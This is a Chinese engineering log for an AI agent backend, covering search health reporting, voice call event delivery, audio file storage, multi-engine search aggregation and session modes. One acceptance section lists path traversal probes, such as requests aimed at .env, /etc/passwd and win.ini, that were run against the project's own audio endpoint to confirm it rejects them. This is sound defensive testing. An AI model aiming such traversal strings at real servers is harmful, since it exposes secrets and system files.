* 后端起在 **18080**（`SEARCH_EVENTS_URL` 指向同一端口），真 key 从 .env 继承、全程未读未打印：
  MCP 子进程真查一次 tavily（`ok=true, provider=tavily, count=3, latency_ms=4210`）→
  `GET /health` 的 `search={provider:tavily, configured:true, fallbacks:[bing_html,ddg_html],
  last_ok_at:"2026-11-27T14:03:13+00:00", last_error:null, key_source:primary,
  calls_ok:1, calls_failed:0}` —— **`last_ok_at` 不再是 null**。
* 制造失败：同一子进程用**假 key** + `SEARCH_FALLBACK_PROVIDERS=""`（关降级）→
  `ok=false, error_code=search_auth_failed` → `/health.search.last_error=
  {code:"search_auth_failed", at:"2026-11-27T14:03:27+00:00", provider:"tavily", latency_ms:3030}`，
  而 `last_ok_at` 仍是上一次成功的时间、`calls_ok:1, calls_failed:1`。
* 真实心跳 body（临时抓包器收下的一条）：`{"ok": true, "provider": "tavily", "code": null,
  "latency_ms": 4515}` —— 四个字段，没有 query、没有来源、没有 key。
* 心跳打向一个**没人监听**的端口（18098）：检索照样 `ok=true, count=3`，进程 exit 0 ——
  失败静默、不影响结果。


## 0.11 语音事件桥 + 音频只读端点 + 令牌会话归属（契约 v1.8.1 增量）

### 0.11.1 问题

通话事件原先只落在插件进程的 .evidence/call/<call_id>.jsonl 里，前端一条也看不见；而"把事件
广播给所有 SSE 流"是错的：A 拨的电话会出现在 B 的对话里。v1.8.1 只解决两件事 ——
**归属**与**通道**。

### 0.11.2 形态：POST /internal/call-events（loopback-only，会话级投递）

* body 白名单 **10 项**：session_id / call_id / event / role / text / at_ms / audio_path /
  outcome / duration_ms / transcript_path；event 只能取 call_start / call_turn / call_end；
* 手写校验（不依赖框架默认 422：那会把出错**值**塞进 detail.input 回显）：多一个字段 → 422
  [{type, field, error}]，**只报字段名与错因**；loopback 在**读 body 之前**判定 → 非本机永远 403；
* 投递：StreamHub.publish(session_id, ("sse", SseEvent(event, data))) —— 只进这一个会话的队列，
  **没有广播路径**；会话不存在 → 404；返回 {"delivered": true, "subscribers": N}
  （subscribers 是**此刻**接住这条事件的活流数量，0 表示用户那一瞬间没在看，不代表丢事件）；
* data 只带白名单里出现过的字段（session_id / event 在外层），所以 call_start 的 data 是
  {"call_id": …}，call_end 带 outcome / duration_ms / transcript_path。

### 0.11.3 令牌 payload 增加 sid

app/voice_approval.py 的 issue(session_id, to, brief) 把 sid 写进 payload；插件侧 verify_token
读回来放进 Grant.sid。**旧令牌（无 sid）仍然验签通过**，只是 sid is None、插件留一条 stderr
warning、且**一条事件都不上报**（归属不明的事件比不上报更糟）。响应体形状不变
（token / expires_at / to / brief_hash）—— sid 只在令牌里，前端不需要知道它。

### 0.11.4 GET /voice/audio/{call_id}/{name}：拒绝穿越，不做"清洗"

三道互相独立的闸门，任何一道都能让请求变成 400/404（**都不可能 200**）：

1. 任一段含 ".." / "/" / "\" / "%" / NUL → 400（裸 "/" 连函数都进不来：路由只匹配一段 → 404）；
2. call_id 必须 ^c-[0-9a-f]{6,16}$（插件现在发 c- + 8 hex），
   name 必须 ^[A-Za-z0-9_-]+\.(mp3|wav)$；
3. (root / call_id / name).resolve() 必须仍 is_relative_to(root) → 400（这条抓的是字符串检查
   看不见的符号链接），文件不存在 → 404。root = VOICE_EVIDENCE_DIR，否则 <仓库根>/.evidence/call
   （与插件 calls.DEFAULT_EVIDENCE_DIR 是同一个目录）。

### 0.11.5 插件侧：尽力上报，缺 sid 就一条都不发

CallEventReporter 在 call_start / 每一轮 call_turn（话术段的每一句我方台词 + 对方按键 / 挂机）/
call_end 时 POST 到 CALL_EVENTS_URL（默认 http://127.0.0.1:8000/internal/call-events）：

* **不阻塞**：daemon 线程发（半双工实时音频，1.5s 的上报超时正好能把"实时"变成"卡顿"）；
* **不冒泡**：线程内任何异常吞掉（死端口、后端没起都算正常），通话继续；
* **不写 stdout**：MCP 的协议通道，一个字节多写就可能让客户端解析崩掉；
* **只发白名单字段**：_emit 里的 script_id / brief_hash / digits / error 在**发出前**就被过滤
  （多一个字段后端就整条 422；error 不在白名单里，故意不发）；
* 缺 sid → 把 events_not_reported: "missing_sid" 写进 JSONL 的 call_start / call_end 两行，
  以及 initiate_call / end_call 的返回值。

### 0.11.6 本机验收证据（2026-11-27）

* cd backend && python -m pytest → **475 passed**（423 基线 + 52 新增，全部在
  tests/test_voice_events.py，不联网：ASGI 直连 + 注入的假 sender / 死端口）。
* 真机端到端（后端 18080，AGENT_MODE=fake，TTS_PROVIDER=qwen-stub）：outbound 会话 s-888cd03e →
  POST /agent/{sid}/voice/approval 200 → MCP(stdio) voice.initiate_call（c-541611f4）→
  continue_call → end_call；**同一条 SSE 流**里按序收到 8 帧语音事件
  （call_start, 6 × call_turn, call_end）。两帧原文：
  * event: call_start / data: {"call_id": "c-541611f4"}
  * event: call_end / data: {"call_id": "c-541611f4", "outcome": "completed",
    "duration_ms": 1155, "transcript_path": ".evidence\call\c-541611f4.jsonl"}
  * 第一帧 call_turn 原文：{"call_id": "c-541611f4", "role": "assistant",
    "text": "按 1 确认明天上午十点上门，按 2 改为其他时间。", "at_ms": 0}
* 音频端点（真实证据目录）：GET /voice/audio/c-541611f4/play_00.wav → **200**,
  content-type: audio/wav, 3884 bytes；play_01.mp3 → **200**, content-type: audio/mpeg。
* 穿越探测（curl.exe --path-as-is，状态码必须 400/404，绝不能 200）：
  * /voice/audio/c-541611f4/play_00.wav（基线）→ 200
  * /voice/audio/c-541611f4/..%2f..%2f..%2fbackend%2f.env → 404
  * /voice/audio/c-541611f4/%2e%2e → 400
  * /voice/audio/c-541611f4/../../backend/.env → 404
  * /voice/audio/c-541611f4/C%3A%5CWindows%5Cwin.ini → 400
  * /voice/audio/c-541611f4/%2Fetc%2Fpasswd → 404
  * /voice/audio/..%2f..%2fetc/play_00.wav → 404
  * /voice/audio/c-541611f4/play_00.txt → 400
* /internal/call-events 真机探测：未知会话 → **404** {"detail":"session not found"}；
  额外字段 api_key=sk-live-DO-NOT-ECHO-1234 → **422**
  {"type":"extra_forbidden","field":"api_key",…} 且响应体里**没有**该值；未知 event → 422 只报
  event；合法 call_end（会话在册）→ **200** {"delivered":true,"subscribers":0}（那一刻没人开着
  流，如实报 0）。
* 缺 sid 的通话：initiate_call / end_call 返回值带 events_not_reported: "missing_sid"，
  JSONL 的 call_start / call_end 两行同样带它，reporter.sent == []（一次都没发）。
* 边界说明：plugins/voice/server.py 有一处**机械性**改动（initiate_call 把 grant.sid 传给
  calls.initiate）—— 不传这一步 sid 到不了通话层，事件归属就无从谈起；改动只有这一个 kwarg。

## 0.12 通话真的落盘音频 + 段结束与整通结束分开（P3a.1）

### 0.12.1 问题：P3a 的音频端点上没有"真音频"

§0.11 做的是**读**那一半：`GET /voice/audio/{call_id}/{name}` 三道闸门都在，签发的名字也对，
但**通话过程中没有任何代码把音频写盘** —— 真机上那个端点只能读到人手拷进去的 wav。验收里那句
"200 + 3884 bytes"因此证明的是"端点会发文件"，不是"通话真的留下了音频"。

第二处瑕疵是重复的 `call_end`。`RehearsalRunner.run()` 收尾时发 `call_end`，而一次 run 只是
**一段**（话术段 / 模型驱动的一句话），`calls.py` 收尾时再发一条整通结束 —— 同一个 JSONL 里两条
`call_end`，测试只好"取最后一条且带 transcript_path"。这条 workaround 本身就是设计缺陷的收据。

### 0.12.2 形态：`play_<NN>.<ext>`，名字确定性可预期

落盘在 `backend/plugins/voice/audio_evidence.py`（`AudioEvidence`），挂在
`calls._DeferredHangupChannel.play()` 上 —— 那是**唯一**一处"这块音频要出去了"的必经之路，
runner 的每一块 `SpeechChunk` 和模型逐句播报都从它过，所以编排层一行参数都不用加，也不会漏块。

* 目录 `<VOICE_EVIDENCE_DIR>/<call_id>/`，与后端 `voice_evidence_root()` 用**同一个**环境变量解析**同一处**
  （默认 `<仓库根>/.evidence/call`），因此 `audio_path` 相对仓库根就能直接拼出 URL；
* 文件名 `play_<NN>.<ext>`：`NN` 两位零填充、从 00 起**按事件流顺序**递增（写失败的那块也占一个位置，
  缺口本身是信息）；`ext` 依**魔数**判定（`ID3` / `\xFF\xFB` → mp3，`RIFF` → wav，其余 → `bin`
  并回 `ext_guessed=True`，事件里标 `audio_path_ext_guessed: true`）。看魔数不看 mime 是因为
  TTS 的 mime 说 mp3、body 是 wav 时，按 mime 命名会让播放器去解一段 RIFF（黑屏、无声）；
* **先写 `.part` 再 `os.replace`**：写到一半失败时，目录里不会留下一个"看起来完整、其实截断"的
  `play_03.wav` —— 证据链里最坏的形态是假证据。

### 0.12.3 两条不许越过的线：失败不打断通话、超限只停写盘

* 单块写失败 → 吞掉异常、JSONL 记一条 `audio_write_failed`（带 `path/index/mime/bytes/error`），
  `play()` 照常播；这种时候 `call_turn` **不带** `audio_path`（"事件里有路径"必须等价于
  "磁盘上有那个文件"）；
* 单通总量超 `VOICE_MAX_AUDIO_BYTES`（默认 50MB）→ 从此不再写盘、记一条 `audio_truncated`，
  `call_end` 里标 `audio_truncated: true`，**通话继续到它自己的结局**。磁盘写满会把同一块盘上的
  JSONL 与会话库一起拖垮，所以这里宁可少录几块音频，也不许把整通电话打短。

`call_turn` 因此同时进 JSONL 与上报（白名单里本来就有 `audio_path`）；`call_end` 追加
`audio_dir / audio_files / audio_bytes / audio_truncated` 四项事实。

### 0.12.4 事件名：runner 发 `segment_end`，整通只有一条 `call_end`

`RehearsalRunner.run()` 的收尾事件由 `call_end` 改为 `segment_end`（字段原样保留：
`outcome / duration_ms / digits / steps / first_audio_ms / error`），
`calls.CallSession._run()` 里那条重复的 `segment_end` 一并删掉；整通那条唯一的 `call_end`
只由 `_finish()` 发（`outcome / duration_ms / transcript_path + 音频四项`）。
配套把"取最后一条 call_end"的 workaround 从 `tests/test_voice_events.py` 里去掉，
`tests/test_voice_rehearsal.py` 的三处 runner 断言改成 `segment_end` 并显式断言
`call_end` **不在**runner 的事件流里。

### 0.12.5 本机验收证据（2026-11-27）

* `cd backend && python -m pytest` → **481 passed**（475 基线 + 6 新增，新文件
  `tests/test_voice_audio_files.py`，不联网：qwen-stub + 8× 加速通道）。
* 真机端到端（uvicorn 临时端口，`AGENT_MODE=fake` / `VOICE_ENABLED=1` / `TTS_PROVIDER=qwen-stub`）：
  outbound 会话 `s-a88ed789` → `POST /agent/{sid}/voice/approval` **200** → MCP(stdio)
  `voice.initiate_call`（`c-543d187c`）→ `continue_call` → `end_call` outcome=completed。
  * `ls .evidence/call/c-543d187c/` → `play_00.wav … play_05.wav`，每块 16044 bytes，文件头都是 `RIFF`；
  * `call_turn` 的 `audio_path` 原文：`.evidence/call/c-543d187c/play_00.wav`（16044 bytes）、
    `play_02.wav` / `play_03.wav` / `play_04.wav` / `play_05.wav` 各 16044 bytes —— 全都真实存在；
    （`play_01` 是开场白被 segmenter 拆成的第二块：一块一个文件，`audio_path` 指向该轮的第一块）
  * `GET /voice/audio/c-543d187c/play_00.wav` → **200**, `content-type: audio/wav`, 16044 bytes（其余 5 个同样 200）；
  * 后端日志里那条链路：`call_start` ×1 → `call_turn` ×6 → `call_end` ×1（同一会话，subscribers=0）。
* mp3 那条命名（同一个真 HTTP 端点）：`c-680eed9d` → `play_00.mp3/01/02`（头 `\xFF\xFB`），
  `GET /voice/audio/c-680eed9d/play_00.mp3` → **200**, `content-type: audio/mpeg`, 4004 bytes。
* 写盘失败仍继续播报（真实文件系统冲突：`<root>/<call_id>` 已是一个普通文件，`mkdir` 必然失败）：
  outcome=**completed**、通道实际播了 3 块、JSONL 里 `audio_write_failed` ×3（第一条原文
  `{"event":"audio_write_failed","index":0,…,"error":"FileExistsError: [WinError 183] …"}`）、
  `audio_truncated` ×0、`call_turn` 带 `audio_path` 的条数 **0**、`call_end.audio_files=0`。
* 唯一 `call_end`：`c-543d187c.jsonl` 共 23 行，`call_end` **1** 条且是最后一行，
  `segment_end` **1** 条（== 段数；模型逐句那几次 run 的 logger 是 None，不进 JSONL）。

## 0.13 让 cordis 变成真正的第二路（P1：多引擎并发聚合 + 时效约束）

### 0.13.1 问题：它只是"形状上"的第二路

渠道清单写进系统提示之后，路由本身是通的（首调 8/8 命中 `search/web_search_fast`），但真模型在
"多源核查"类意图下的行为是：**反复调 fast 换查询词**，几乎不切 cordis。这不是提示词缺一句话，
而是 cordis 那一路当时**只有一个引擎**（`www.bing.com/search` 的 HTML 结果页）。而本机实测
（2026-11-28）Bing 的 HTML 结果页对中文核查询问返回的是**随机诱饵页**：

* 问 `2024 年图灵奖颁给了谁` → 返回 `baike.baidu.com/item/2024年`、`中国统计年鉴2024`、
  `万年历2024年日历表`、`豆瓣2024年度电影榜单`（跟图灵奖无关，像"只取了 2024"）；
* 问 `图灵奖` → 返回 4 条 `DeepSeek官网/网页版`；
* 换 `cn.bing.com` / `form=QBRE` / `count=20` / `setmkt=en-US` 都一样，甚至换出 `双色球开奖`、
  `Q块世界`、`有赞`。

也就是说：**"多源核查"这个卖点当时连一个可用来源都给不出**。模型不切它是理性的——那条路拿到的
东西比 fast 少，还没有来源佐证。

### 0.13.2 形态：并发 ≥2 个引擎 + 跨引擎去重 + 早退宽限（`backend/cordis/sidecar.mjs`）

`search` 插件从"一次 GET"变成"一次并发查多个独立索引并聚合"：

* 引擎表内建三个解析器（结构各不相同，都只认结果块，不吃导航/广告）：
  `so_html`（360：`<h3 class="res-title">` 里的 `data-mdurl` 才是真地址，`href` 是 `so.com/link` 跳转）、
  `bing_html`（`li.b_algo` 的 `h2 > a`）、`ddg_html`（`class=result__a`，真地址在 `uddg=` 参数里）。
  指向搜索站自己的链接（`so.com`/`bing.com`/`duckduckgo.com`，即跳转页与 AI 卡片）一律丢弃。
* **并发**：`CORDIS_SEARCH_ENGINES` 里的引擎同时发请求，顺序即优先级。
* **去重**：先按归一化 url 归并（丢 fragment/尾斜杠/`utm_*`/`spm`，host 去 `www`），同一篇被多个
  引擎命中时合成一条并带 `engines[]` + `cross_engine_hits`；再按**可注册域名**封顶，**同一域名最多 2 条**
  （`news.qq.com` / `www.qq.com` / `m.qq.com` 是同一个来源）。
* **排序**：`cross_engine_hits desc` → 引擎优先级 `asc` → 引擎内名次 `asc`。跨引擎命中永远第一关键字：
  "两个独立索引都说这件事"正是交叉核对要的证据，不该被引擎先后顺序压下去。
* 返回体（成功）：

```json
{"ok":true,"query":"…","engines":["so_html","bing_html"],"count":5,
 "results":[{"rank":1,"title":"…","url":"…","snippet":"…","engine":"so_html",
             "engines":["so_html","bing_html"],"domain":"qq.com","cross_engine_hits":2}],
 "skipped":[{"engine":"ddg_html","code":"search_timeout","reason":"DuckDuckGo 超过 1200ms 仍未返回，已放弃等待（其余引擎已给出结果）"}],
 "attempts":[{"engine":"ddg_html","code":"search_timeout"}],"latency_ms":1653}
```

* 三层时间预算，缺一层就会出各自的事故：
  * **总预算 8s**（`CORDIS_SEARCH_TIMEOUT_MS`）：一次 search 调用的天花板；
  * **单引擎 5s**（`CORDIS_SEARCH_ENGINE_TIMEOUT_MS`）：单引擎硬上限，`withDeadline()` 自己收口
    （不指望底层 fetch 理会 `AbortSignal`），所以解析/读体卡住也一样会被判死；
  * **早退宽限 1.2s**（`CORDIS_SEARCH_GRACE_MS`）：**一旦已经有引擎交回结果**，仍在跑的引擎最多再等
    这么久就被 abort 并记进 `skipped`。触发条件刻意不是"已经收够 max_results"——本机实测
    DuckDuckGo 是 TCP 层常挂，个别引擎给的结果本来就少于 max_results 时"收够"永不成立，于是一次
    调用会白等满单引擎上限（5s），第二路变成最慢的那一路。
* **失败口径**：任何单引擎失败/超时/解析为空都只进 `skipped`，整体仍 `ok:true`；**全部引擎都没结果
  才 `ok:false`**，错误码取优先级最高的那个引擎的码，`attempts` 列出每个引擎的码，message 明说
  "本次检索没有成功，请不要声称已经查过"。错误码与 `app/tools/search/governance.py` 同一套字符串：
  `search_auth_failed` / `search_rate_limited` / `search_timeout` / `search_unreachable` /
  `search_http_error` / `search_no_results` / `search_not_configured`。
* 端点可换：`CORDIS_SEARCH_ENDPOINT_<引擎名>` 覆盖单个引擎（`CORDIS_SEARCH_ENDPOINT` 是 Bing 的旧名，
  向后兼容）；未知引擎名被忽略而不是报错，`CORDIS_SEARCH_ENGINES` 为空才 `search_not_configured`。

### 0.13.3 为什么默认顺序是 `so_html,bing_html,ddg_html`（不是 bing 在前）

同一句 query、同一台机器、同一时刻（2026-11-28）实测结果页：

| 入口 | 结果 |
| --- | --- |
| `www.so.com/s?q=2024 年图灵奖颁给了谁` | 200，返回 知乎/东方财富/网易/澎湃 四条**正是这条新闻** |
| `cn.bing.com/search?q=…` | 200，返回"2024年_百度百科/中国统计年鉴/万年历/豆瓣年度榜单"（诱饵） |
| `www.bing.com/search?q=…` | 200，同上（诱饵） |
| `html.duckduckgo.com` / `lite.duckduckgo.com` | TCP 层 ConnectTimeout（6s 断） |
| `www.mojeek.com` | 403；`search.brave.com` / `www.startpage.com` TCP 超时 |
| `www.ecosia.org` | 200 但被跳到 Bing 的国内落地页（`msn.cn` / `beian.miit.gov.cn`），不可解析 |

所以 360 排第一，Bing 仍留在链上（换出口它是对的，而且是免 key 的通用兜底），DuckDuckGo 保留在链上
并靠 `skipped` 说明它这次没成。**这正是"单引擎失败不许拖垮整体"要解决的形态**，不是靠删引擎绕过。

### 0.13.4 桥：透传，不许裁剪（`backend/app/cordis_bridge.py`）

桥本来就没有字段裁剪（`_as_text` 只 `json.dumps` 一次），这次把这条**写成硬约束**：`skipped` /
`engines` / `cross_engine_hits` 是"多源核查"能不能被模型用上的证据，桥这一层吃掉字段，模型看到的就是
一个"凭空出现的结果列表"。同时明确：`call()` 已经是 `async` 且内部 `asyncio.to_thread`，调用方
**不要再套一层**（多一次线程切换，还会让"是谁超时"变得说不清）。

### 0.13.5 提示词：把差异写成可判定的，但不写硬规则（`backend/app/modes.py` 渠道清单）

* fast = "单点事实、最新单条信息（某个数是几、今天的天气、刚发布的公告）…… 不需要交叉核对时它就是最短的路"；
* cordis = "多源交叉核查——需要 ≥2 个独立来源互相印证、或需要把多个来源链接并列给用户时用"，并说明
  返回体里 `results[].engines` / `cross_engine_hits` 表示"哪几条被几个引擎同时命中"，`skipped` 表示
  "哪个引擎没成（engine + code + reason）"；
* 补一条**两个渠道都适用**的语义：返回体 `ok=false` 表示这次没有检索成功（看 `error.code`），
  不得声称已检索/已核对；有引擎被 `skipped` 时剩下的结果仍是真的，但要如实说明覆盖范围。

没有写"必须用 cordis"这类硬规则：路由仍是模型自主的（实测两次运行里两条核查类意图的分工并不相同）。

### 0.13.6 本机验收证据（2026-11-28）

* `cd backend && python -m pytest` → **498 passed**（481 基线 + 17 新增，新文件
  `tests/test_cordis_search_aggregate.py`，**不联网**：`node -e` 先替换 `globalThis.fetch` 再动态
  import sidecar，走真实 NDJSON 协议；fixture 覆盖 同域名 3 条/跨引擎同名 url/单引擎挂死/单引擎 403·429·500·
  连接失败/引擎列表为空）。覆盖：去重、跨引擎排序、单引擎超时不影响 ok、全失败才 ok:false、
  `skipped` 结构、错误码与 `governance` 一致（直接引用其常量，不硬编码字符串）。
* `python scripts/verify_search_channels.py`（同一批 4 条 query，两条通道都走线上同一条代码路径：
  fast = `providers.search()`，cordis = `SidecarBridge.call("search")`）：

```
意图             fast 域名    cordis 域名   fast ms   cordis ms   来源交集
多源核查                 5            5      1364        1669   共同域名 0（fast 独有 5 / cordis 独有 5）
单点事实                 4            4      1062        1445   共同域名 2
版本特性                 4            3      1135        1447   共同域名 1
最新发布                 3            5       887        1373   共同域名 0（fast 独有 3 / cordis 独有 5）

多源核查那一条的两行原文：
search/web_search_fast  True        5          5      1364  -
cordis/search           True        5          5      1669  ddg_html:search_timeout
  [PASS] 多源核查：fast 已铺满（5 个域名，1.2 倍=6 不可达），退化为 cordis 独立域名 5 >= 2
  [PASS] [多源核查] cordis 延迟 1669ms <= 2.5×1364ms = 3410ms
（延迟 = 通道自己上报的 latency_ms；cordis 的 node 往返在预热调用里吃掉，不混进延迟对比）
ALL CHECKS PASSED（退出码 0）
```

cordis 的域名数会随上游供给浮动（另一次运行里"多源核查"是 cordis 4 vs fast 5 —— 那一轮 Bing 颗粒无收），
所以断言按 §0.13 约定走退化分支（cordis ≥ 2），并把每次运行的真实数字整表打印出来，不做挑样。
任一条通道 `ok=false` 时脚本打印 reason 并以**退出码 2**跳过（已实测：`--provider none` → 退出码 2）。

* 真模型路由没有被改坏：`python scripts/verify_search.py --rounds 1 --provider tavily`（含子智能体
  隔离那一回合）→ **首调命中 4/4**、整回合零工具调用 **0/4**、`ALL CHECKS PASSED`；另一次
  `--skip-isolation` 同样 4/4。两次运行里模型都是**按意图分工**的（天气/新闻 → fast；
  多源核查/严肃事实核查 → 有一次两条都切到 cordis、另一次切了一条）。

**所以 cordis 现在在什么意图下比 fast 更强（用数字说话）**：

1. **"最新发布/发散型"查询：独立来源数 5 vs 3（1.67×）**，两条通道来源交集 **0 个域名** —— cordis
   把两个不同索引的结果并起来，正好补上 fast 那 3 个来源盖不到的站点；
2. **"多源核查"：独立域名数打平（5 vs 5），但来源交集 0 个域名** —— 两条路给的是**不同索引的不同站点**
   （fast：界面/财新/维基/YouTube；cordis：知乎/东方财富/网易/澎湃），所以"换一条路再核一遍"是有增量
   校验价值的，而不是把同一批结果重排；
3. **不需要 key**：cordis 这条路的凭据为零（一次出站 GET、无 key、无写入），tavily 缺席/限流时它照常工作；
   代价是延迟高 **1.0–1.6×**（最坏 1669ms vs 1364ms，仍 < 2.5×）。
4. 反过来，cordis 在"版本特性"那条上**更弱**（3 vs 4 个域名）：本网络 Bing 返回诱饵页颗粒无收、
   而 360 的结果集中在 `blog.csdn.net` 被"同域名 2 条"裁掉。这个数字不做美化——它说明聚合的上限
   取决于引擎供给，Bing 那条腿恢复（换出口）才会变好。

### 0.13.7 已知遗留（都不在本次文件边界内）

* **cordis 的 `ok:false` 不是 MCP `isError`**：`backend/mcp/cordis_server.py` 只把传输/插件异常映射成
  `isError:true`，而聚合体的 `ok:false` 是正常返回的结构化载荷，所以它以普通 tool result 文本到达模型。
  缓解已经上了两层（提示词里明确"`ok=false` = 没有检索成功、不得声称已检索"，加上 `results:[]`、
  `error.code`、`skipped` 的明文原因）。根治需要把 `payload.ok === false` 映射成 `isError`（与
  `search_server.py` 对齐），那要改 `backend/mcp/cordis_server.py`，本次边界外。
* **Bing 生态投毒是本网络/本出口的问题**，不是解析缺陷：换出口只改 `CORDIS_SEARCH_ENDPOINT_BING_HTML`，
  不改代码。
* 本沙箱里 pytest 的 `tmp_path` 落在被拒的临时目录（`PermissionError [WinError 5]` 扫 `pytest-of-*`），
  所以新测试**不落盘**：mock 与 fixture 全走 `node -e` + 环境变量。

## 0.14 脚本正名 + 端口约定（P2）

1. 下划线临时脚本正名入册：`_p3b_backend8000.ps1` → `scripts/run-backend-fake.ps1`（fake 模型 + `VOICE_ENABLED=1` + `qwen-stub` TTS，起 8000）、`_p3b_frontend_clean.ps1` → `scripts/run-frontend-local.ps1`（vite 5175，不注入 `VITE_API_BASE`，相对路径由 vite 代理到 8000）；过时的 `_p3b_backend.ps1`（8011）/ `_p3b_frontend.ps1` 已删，`scripts/` + 根 `*.md`/`*.ps1` 里已无 `_p3b_` 引用。
2. `.tmp/simulate_call.py` 提升为正式件 `scripts/simulate_call.py`：后端地址改读环境变量 `SIMULATE_BASE`（缺省 `http://127.0.0.1:8000`），用法写进 README §11。
3. 端口约定：**8000 = 后端**（`frontend/vite.config.ts` 的代理 target 硬编码指向它），5175 = 联调前端推荐端口，5173 = `dev.ps1` 真模型模式的前端端口；前端**永不**注入指向非 8000 的 `VITE_API_BASE` —— proxy target 与前端绝对地址是两套，错配的结果是「页面能开、一用就 502」。`run-backend-fake.ps1` 另加 `-Port`（默认 8000）仅用于「本机 8000 已被占用时验证脚本本身」，默认值不改。

## 0.15 chat 模式开放 ask + 会话模式落索引 + 开发脚本补语音默认值（v1.8.2）

用户实测暴露的两处缺口（契约 §3.7 / §3.9，脚本配置），本节记录改法与证据。

1. **chat 模式开放 `ask`（`backend/app/modes.py`）**：`CHAT: ModeSpec(CHAT, ("ask",), ("mcp",), _CHAT_PROMPT)`。原先是 `((), ())`——工具面和 server 面双双清空，结果是"AI 无法向用户确认"：`ask`（`ask_user`）整条通道被拿掉，chat 场景的 HITL 直接断掉。现在 chat = **只有 ask**（`read/ls/grep/find`、`search`、`agents`、`cordis`、`voice` 仍然一个都不挂），工具面只留 `mcp` 网关；两者必须同时成立：只有 `mcp` 而没有可连的 server，SDK 会把 `mcp` 从工具面下掉（docs/sdk-notes §24）。`_CHAT_PROMPT` 同步改写：仍强调"只有对话能力、要动手请切 work 开新会话"，但把 `ask` 的 server key / 工具名 / 调用形状写清楚，并明确"宁可提问也不要替用户假设答案"。
2. **会话模式落索引（`session_store.py` + `main.py`）**：索引行新增 `mode` 字段，**只在建行时写**（`record()` 的创建分支），后续每轮 `record()` / `set_title()` 都不碰它——模式在会话生命周期内不可变（§3.9），这也让 `PATCH /sessions/{id}` 改名不可能顺带改模式。`GET /sessions` 每行返回 `mode`；读侧用 `session_store.entry_mode()`（内部 `coerce_mode()`）兜底：**没有 `mode` 键的老行返回 `"work"`**（历史默认值，不猜成 chat）；值不是三个合法值之一时同样退到 `work`。`SESSION_PERSIST=0`（纯内存）时不读台账，改从 `registry.entries()` 列活会话，`mode` 取自 `SessionEntry.mode`（缺省 `work`），时间戳诚实返回 `null`（没有台账可读，不编造）。
3. **开发脚本补语音默认值（`scripts/dev.ps1`、`scripts/run-backend.ps1`）**：两个脚本原来一个 `VOICE_*` 都不设，真模型模式下 voice 必然 fail closed（申请令牌 → 409 `voice is disabled`，插件侧 → `error.code=secret_missing`）。现补 `VOICE_ENABLED=1`、`VOICE_APPROVAL_SECRET=dev-voice-secret`、`VOICE_ALLOWED_NUMBERS=+8613800000000`（明显是测试号），每个变量都注明**仅开发用、生产必须用 secret 注入**。`run-backend-fake.ps1` 本来就有这三项，未改。

**验收证据（2026-12-01，本机）**

- `cd backend && python -m pytest` → **516 passed**（基线 510 + 新增 6：chat 门控/prompt、chat 真的能反问、`/sessions` 回 mode、老行缺 mode → work、改名不改 mode、纯内存列活会话）。
- 真机（fake 模型，端口 8123，独立 `SESSION_DIR`/`MCP_CONFIG_PATH`）：`POST /agent/stream {"mode":"chat"}` → `GET /agent/{sid}/state` = `{"mode":"chat","mcp_servers":["ask"]}`；chat 模式下渲染出的 `.mcp.json` 只有 `ask` 一个 server；该会话 turn 进行中，用**真** `backend/mcp/ask_server.py`（stdio JSON-RPC，`ASK_BACKEND_URL` 指向该实例）调 `ask_user` → SSE 收到 `question` 帧 `{"question_id":"q-0d51b0","header":"口吻","question":"要我用哪种口吻介绍自己？","options":[{"label":"正式"},{"label":"随意"}]...}`，`POST /agent/{sid}/answer {"labels":["正式"]}` → 工具结果 `{"content":[{"type":"text","text":"用户选择：正式；自定义补充：无"}],"isError":false}`，turn 正常 `done(settled)`。后端日志：`ask registered id=q-0d51b0 streams=['s-9c75def4']` → `ask q-0d51b0 -> answered in 0.0s`。
- `curl /sessions` 两条记录：`{"session_id":"s-9c75def4",...,"mode":"chat","active":true}` 与手工塞进索引、**没有 `mode` 键**的旧行 `{"session_id":"s-legacy1",...,"mode":"work","active":false}`；`PATCH /sessions/s-9c75def4 {"title":"改名测试","mode":"work"}` 之后 `mode` 仍是 `chat`。

## 0.16 模式不可变 + chat 保留 ask：设计定稿（用户已确认保留）

**两条设计决定（用户拍板"保留"，不是临时状态）**

1. **模式在会话生命周期内不可变**：模式只在"空会话首屏"选一次；会话建立后，后端对该会话换模式一律 `409 mode is fixed for this session; start a new session to switch`，前端把选择器从顶栏移到首屏（hero 胶囊三段），进入会话后首屏消失、只留一枚只读 `模式 X` 标记。
   - 为什么不做"随时切"：`.mcp.json` 是 `Session.create()` 时的快照（§0.6.1 / sdk-notes §24），会话中途换模式只能重建会话，而重建会丢当前上下文与工具调用历史——"看起来能切、实际换了个会话"比"明确要求新会话"更容易误导。
   - 与会话列表的契约：`GET /sessions` 每行带 `mode`（v1.8.2），列表按模式显示徽标并可筛选；旧会话缺 mode 时回落 `"work"`。
2. **chat 模式保留 `ask`（且只保留它）**：纯对话不给读写/搜索/子智能体，但**必须保留"向你提问确认"**——否则 chat 场景的 HITL 整条断掉（用户实测症状：AI 只能说"我没有工具"）。
   - 强制点在 `modes.py` 的模式表（`CHAT: ("ask",) / ("mcp",)`），不是提示词；`_CHAT_PROMPT` 只负责把 server key / 工具名 / 调用形状写清楚。

**留档的两条已知边界**

- **历史会话的徽标一律显示"执行"**（`work`）：那 145 条会话建于 `mode` 字段存在之前，按契约回落 `work`。**不做回填**——按当时的 `mcp_servers` 反推模式会猜错（chat 现在也挂 ask，与 work 的子集重叠），猜错比承认"不知道"更糟。
- **`presentation` 与 `preset` 是两个维度**：判断"当前是不是某个 agent preset"不能看有没有 `run_code`（那只是 `presentation` 的取值），要看宿主/界面给出的 preset 身份。本轮就因此误判过一次（把 fake 实例判成 real 实例、把普通会话判成非梁神模式）。

## 0.17 工作权限两档（permission）+ 自带路径校验的 fs 写工具（v1.8.3）

### 0.17.1 问题：SDK 的 `write`/`edit` 根本没有 cwd 约束

实测（2026-12，`super-agent-sdk 0.0.39`）：内置 `write` 把文件写到 `%TEMP%`、`edit` 改 `%TEMP%` 下的文件、`read` 读 `C:\Windows\win.ini`，**三件事全部成功、零报错**。内置工具面是 `read/ls/grep/find/write/edit/bash/mcp`（按需请求就给），所以"工作区内修改"这句话在 SDK 那边是不成立的。

